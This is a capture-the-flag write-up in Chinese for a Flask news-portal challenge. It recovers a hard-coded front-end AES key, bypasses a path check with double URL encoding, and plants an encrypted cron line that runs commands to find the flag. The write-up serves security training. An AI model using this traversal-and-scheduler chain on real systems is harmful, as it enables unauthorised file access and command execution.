# 蓝鲨大学新闻网

本题的题目描述中特意强调定时任务，可能有 Linux 的 `/etc/cron.d`。

## 信息收集

进入只有首页和 `/report` 两个页面，首页下方有行小字像是"定时任务已执行 11 次"，数字按时递增。

![报料页面](trace/report.png)

先扒一下源码看看运行逻辑：

```html
<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>蓝鲨大学新闻网</title>
<script src="/portal/static/vendor/aes.js"></script>
<script src="/portal/static/portal-crypto.js"></script>
<link rel="stylesheet" href="/portal/static/portal.css">
<style>
...
    // 统一走门户的文件上传接口（path 与 data 均为加密后的密文）
    function submit(rel, b64, onDone) {
      var body = 'path=' + encodeURIComponent(legacyEncryptPath(rel)) +
                 '&data=' + encodeURIComponent(legacyEncryptData(b64));
      st.textContent = '正在提交…';
      fetch('/portal/public/file/imageUploadBase64', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: body
      }).then(function (r) { return r.json(); }).then(function (res) {
...
        var rel = 'report/rp_' + Date.now() + '.png';
        submit(rel, b64, function () {
          preview.src = '/portal/public/file/getImg?path=' + encodeURIComponent(rel);
...
      var rel = 'report/article_' + Date.now() + '.txt';
```

## 前端加密

分别看一下 `aes.js` 和 `portal-crypto.js`：

```javascript {title="aes.js"}
/*!
 * 旧版移动端上传组件内置的 AES 实现（AES-128-ECB + PKCS7 填充）
 * 暴露两个入口（入参/出参均为 base64）：
 *   encryptBase64(text, keyBase64)              —— 加密路径等文本
 *   encryptBytesBase64(dataBase64, keyBase64)   —— 加密图片/稿件等字节流
 * ES5 语法（兼容老移动端内核）；查表由构建脚本生成，避免手抄出错。
 */
var AESECB = (function () {
```
```javascript {title="portal-crypto.js"}
var UPLOAD_CRYPTO = {
    algorithm:    "AES",
    mode:         "ECB",
    padding:      "PKCS7",
    keyBase64:    "UDBydGFsVXBsb2FkS2V5MQ==",   // P0rtalUploadKey1
    outputEncoding: "base64"
};
```

图像和文本通过 `/portal/public/file/imageUploadBase64` 接口上传，抓个包看看：

![上传请求包](trace/request.png)

看到文件上传到了 `/tmp/portal/uploads` 目录下。

## 任意文件读写

前端逻辑决定文件只能上传到 `/uploads` 目录，该怎么写入上级目录并读取呢？

由于是 Flask 应用，尝试拉取 `app.py`。

![单层编码被禁止](trace/url.png)

单层url编码被禁止，尝试双重编码绕过校验。

![目录穿越读取 app.py](trace/路径穿越.png)

路径穿越成功，发现存在日志文件 `scheduler.log`。

```python {title="app.py"}
# 与 docker-entrypoint.sh 里 portal-scheduler 心跳任务写入的日志路径保持一致
SCHEDULER_LOG = os.environ.get("PORTAL_SCHEDULER_LOG", "/var/portal/scheduler.log")
```

## 定位定时任务

以同样的方式访问：

```text
run 2026-12-14T16:07:01Z uid=10001 scheduler=/opt/scheduler.sh dir=/tmp/portal/scheduler.d jobs=/tmp/portal/jobs
run 2026-12-14T16:08:01Z uid=10001 scheduler=/opt/scheduler.sh dir=/tmp/portal/scheduler.d jobs=/tmp/portal/jobs
run 2026-12-14T16:09:01Z uid=10001 scheduler=/opt/scheduler.sh dir=/tmp/portal/scheduler.d jobs=/tmp/portal/jobs
```

发现 `scheduler.sh` 间隔 1 分钟执行一次任务，继续拉取：

```sh {title="scheduler.sh"}
#   * 文件最后一行若没有换行结尾，read 读不到，天然被跳过
...
        # 每分钟一行心跳，首页“定时任务已执行 N 次”依赖它。
        # 同一行带上调度器自身路径与目录：这是运维日志的正常自描述，也是选手在
        # 只读根环境下定位“执行原语”的线索；其中不含任何 flag 路径。
        echo "run $(date -u +%Y-%m-%dT%H:%M:%SZ) uid=$(id -u) scheduler=/opt/scheduler.sh dir=$DIR jobs=$OUT" >> "$LOG"

        for f in "$DIR"/*; do
            [ -f "$f" ] || continue
            base=${f##*/}
            case "$base" in
                *.*) continue ;;   # cron.d 规则：文件名带点不加载
            esac

            while IFS= read -r line; do
                printf '%s\n' "$line" | {
                    # 本块是管道子 shell：关闭路径名展开，避免 match_field 里
                    # 未加引号的 $spec 把 "*" 展开成当前目录文件名
                    set -f
                    # 外层 while 用了 IFS= read，ash 里 IFS 可能为空；这里显式
                    # 用空格+制表符分隔字段（与 cron.d 一致）
                    IFS=$(printf ' \t') read -r f_min f_hour f_dom f_mon f_dow f_user cmd || exit 0
                    case "$f_min" in ''|'#'*) exit 0 ;; esac
                    [ -n "$cmd" ] || exit 0
```

攻击链已经很明显了，通过路径穿越将恶意文件上传到 `/tmp/portal/scheduler.d` 下，让定时任务自动执行，再将结果返回到可以获取的路径。

## 构造 payload

注意句末换行；前五个时间占位，第六个是用户，传入的第七个字串才是命令；构造 payload：

```text
* * * * * root ls -la /tmp/portal/ > /tmp/portal/uploads/out.txt 2>&1 ; grep -r "flag" /tmp/portal/ >> /tmp/portal/uploads/out.txt 2>&1\n
```

在控制台用 `AESECB.encryptBase64()` 函数加密：

![控制台加密](trace/encrypt.png)

发送 payload：

![发送 payload](trace/payload.png)

一分钟后访问路径 `/portal/public/file/getImg?path=out.txt`，得到 flag：

![获取 flag](trace/flag.png)
